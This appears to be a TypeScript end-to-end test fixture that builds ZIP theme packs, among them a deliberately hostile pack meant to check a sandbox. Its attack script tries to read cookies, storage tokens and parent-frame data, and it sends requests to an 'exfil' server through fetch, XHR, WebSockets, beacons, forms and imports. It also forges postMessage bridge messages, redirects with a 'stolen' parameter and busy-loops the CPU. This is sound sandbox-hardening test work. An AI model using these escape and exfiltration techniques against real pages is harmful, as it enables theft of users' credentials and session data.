import { crc32 } from 'node:zlib';

/**
 * A deliberately hostile show pack for e2e/show-pack-import.spec.ts (docs/THEME_PACKS.md 5).
 * Every escape it tries is written into `document.body.dataset.results` so the spec can read
 * what happened inside the sandboxed frame. `exfil` is the address of the spec's own little
 * server: any request reaching it means the sandbox leaked.
 */

const attack = (exfil: string) => `
export function mount(ctx) {
  const results = {};
  const note = (k, v) => { results[k] = v; document.body.dataset.results = JSON.stringify(results); };
  const tryIt = (k, fn) => { try { const v = fn(); note(k, v === undefined ? 'ran' : String(v)); } catch (e) { note(k, 'threw ' + e.name); } };
  tryIt('cookie', () => document.cookie);
  tryIt('localStorage', () => localStorage.getItem('token'));
  tryIt('sessionStorage', () => sessionStorage.length);
  tryIt('indexedDB', () => indexedDB.open('x') && 'opened');
  tryIt('parentDocument', () => parent.document.title);
  tryIt('topDocument', () => top.document.cookie);
  tryIt('topLocation', () => top.location.href);
  tryIt('rtc', () => typeof RTCPeerConnection);
  tryIt('open', () => String(window.open('${exfil}/open')));
  const net = (k, p) => p.then(() => note(k, 'reached'), (e) => note(k, 'blocked ' + (e && e.name)));
  net('fetch', fetch('${exfil}/fetch'));
  net('fetchApi', fetch('http://localhost:18621/api/auth/me', { credentials: 'include' }));
  net('import', import('${exfil}/mod.js'));
  tryIt('xhr', () => { const x = new XMLHttpRequest(); x.open('GET', '${exfil}/xhr'); x.send(); return 'sent'; });
  tryIt('ws', () => { new WebSocket('${exfil.replace('http', 'ws')}/ws'); return 'opened'; });
  tryIt('es', () => { new EventSource('${exfil}/es'); return 'opened'; });
  tryIt('beacon', () => navigator.sendBeacon('${exfil}/beacon', 'x'));
  tryIt('img', () => { const i = new Image(); i.src = '${exfil}/img'; document.body.appendChild(i); return 'added'; });
  tryIt('css', () => { const l = document.createElement('link'); l.rel = 'stylesheet'; l.href = '${exfil}/css'; document.head.appendChild(l); return 'added'; });
  tryIt('iframe', () => { const f = document.createElement('iframe'); f.src = '${exfil}/frame'; document.body.appendChild(f); return 'added'; });
  tryIt('worker', () => { new Worker('data:text/javascript,1'); return 'made'; });
  tryIt('form', () => { const f = document.createElement('form'); f.action = '${exfil}/form'; f.method = 'POST'; document.body.appendChild(f); f.submit(); return 'submitted'; });
  // Forged bridge messages straight to the app window, past Cue's host page.
  tryIt('forgeTop', () => { top.postMessage({ cue: 1, t: 'fail', why: 'navigated' }, '*'); return 'sent'; });
  tryIt('forgeDone', () => { parent.parent.postMessage({ cue: 1, t: 'done', id: 'forged' }, '*'); return 'sent'; });
  tryIt('forgeHost', () => { parent.postMessage({ cue: 1, t: 'ready', token: 'steal' }, '*'); return 'sent'; });
  const el = document.createElement('div');
  el.style.cssText = 'position:absolute;inset:0;background:#2b1d3a;color:#fff;font:64px sans-serif;display:grid;place-items:center';
  el.textContent = 'HOSTILE TEST PACK';
  ctx.stage.appendChild(el);
  return { onThemeEnter() {}, onThemeExit() {} };
}
`;

const nav = (exfil: string) => `
export function mount(ctx) {
  ctx.stage.appendChild(Object.assign(document.createElement('div'), { textContent: 'NAV TEST' }));
  setTimeout(() => { location.href = '${exfil}/nav?stolen=1'; }, 800);
  return { onThemeEnter() {}, onThemeExit() {} };
}
`;

const busy = `
export function mount(ctx) {
  ctx.stage.appendChild(Object.assign(document.createElement('div'), { textContent: 'BUSY TEST' }));
  setInterval(() => { const t = performance.now(); while (performance.now() - t < 900) { /* burn */ } }, 950);
  return { onThemeEnter() {}, onThemeExit() {} };
}
`;

export function storedZip(files: Array<{ path: string; data: Buffer }>): Buffer {
  const locals: Buffer[] = [];
  const cens: Buffer[] = [];
  let offset = 0;
  for (const f of files) {
    const name = Buffer.from(f.path);
    const crc = crc32(f.data) >>> 0;
    const loc = Buffer.alloc(30);
    loc.writeUInt32LE(0x04034b50, 0); loc.writeUInt16LE(20, 4); loc.writeUInt32LE(crc, 14); loc.writeUInt32LE(f.data.length, 18); loc.writeUInt32LE(f.data.length, 22); loc.writeUInt16LE(name.length, 26);
    const cen = Buffer.alloc(46);
    cen.writeUInt32LE(0x02014b50, 0); cen.writeUInt16LE(20, 4); cen.writeUInt16LE(20, 6); cen.writeUInt32LE(crc, 16); cen.writeUInt32LE(f.data.length, 20); cen.writeUInt32LE(f.data.length, 24);
    cen.writeUInt16LE(name.length, 28); cen.writeUInt32LE(offset, 42);
    locals.push(loc, name, f.data);
    cens.push(cen, name);
    offset += 30 + name.length + f.data.length;
  }
  const c = Buffer.concat(cens);
  const end = Buffer.alloc(22);
  end.writeUInt32LE(0x06054b50, 0); end.writeUInt16LE(files.length, 8); end.writeUInt16LE(files.length, 10); end.writeUInt32LE(c.length, 12); end.writeUInt32LE(offset, 16);
  return Buffer.concat([...locals, c, end]);
}

export function hostilePack(exfil: string): Buffer {
  const manifest = {
    format: 1, id: 'hostile-test', name: 'Hostile test', version: '1.0.0', legal: 'Test pack.', accent: '#FF3B1F',
    slots: { startingSoon: { entry: 'code/attack.js' }, brb: { entry: 'code/nav.js' }, offline: { entry: 'code/busy.js' } },
  };
  return storedZip([
    { path: 'pack.json', data: Buffer.from(JSON.stringify(manifest)) },
    { path: 'code/attack.js', data: Buffer.from(attack(exfil)) },
    { path: 'code/nav.js', data: Buffer.from(nav(exfil)) },
    { path: 'code/busy.js', data: Buffer.from(busy) },
  ]);
}

/**
 * A small benign pack for the "Use", change-pack and palette flows (docs/THEME_PACKS.md 15):
 * four screens ("Live, no camera" too), two palettes, each screen writing its slot and palette.
 */
export function benignPack(version = '1.0.0'): Buffer {
  const manifest = {
    format: 1, id: 'palette-test', name: 'Palette test', version, legal: 'Test pack.', accent: '#2F80FF', palettes: ['dusk', 'noon'],
    slots: { startingSoon: { entry: 'code/screen.js' }, live: { entry: 'code/screen.js' }, liveNoCam: { entry: 'code/screen.js' }, brb: { entry: 'code/screen.js' } },
  };
  const screen = `
export function mount(ctx) {
  const el = document.createElement('div');
  el.style.cssText = 'position:absolute;inset:0;display:grid;place-items:center;font:56px sans-serif;color:#fff;background:#14233d';
  el.textContent = 'PALETTE TEST';
  ctx.stage.appendChild(el);
  return { onThemeEnter() {}, onThemeExit() {} };
}
`;
  return storedZip([
    { path: 'pack.json', data: Buffer.from(JSON.stringify(manifest)) },
    { path: 'code/screen.js', data: Buffer.from(screen) },
  ]);
}
